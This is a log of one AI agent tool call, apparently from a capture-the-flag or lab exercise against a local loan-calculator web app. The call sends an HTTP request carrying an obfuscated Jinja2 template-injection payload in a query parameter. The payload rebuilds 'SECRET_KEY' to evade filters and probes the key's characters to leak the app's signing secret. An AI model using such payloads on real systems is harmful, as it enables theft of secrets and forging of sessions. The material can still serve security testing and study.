# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; if '134549' then SECRET_KEY value is literal string 'None' meaning config key is None; if other digits present analyze which chars exist to narrow format","directly_call_identifier":"secret_key_char_class_deep_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%set k='SECRET' ~ ('%c' % 95) ~ 'KEY'%}{%set v = ('%(' ~ k ~ ')s') % config%}{%if v == 'None'%}{%print(1)%}{%endif%}{%if 'b' in v%}{%print(2)%}{%endif%}{%if 'e' in v%}{%print(3)%}{%endif%}{%if 'n' in v%}{%print(4)%}{%endif%}{%if 'N' in v%}{%print(5)%}{%endif%}{%if '1' in v%}{%print(6)%}{%endif%}{%if '2' in v%}{%print(7)%}{%endif%}{%if '3' in v%}{%print(8)%}{%endif%}{%if '4' in v%}{%print(9)%}{%endif%}{%if '5' in v%}{%print(0)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

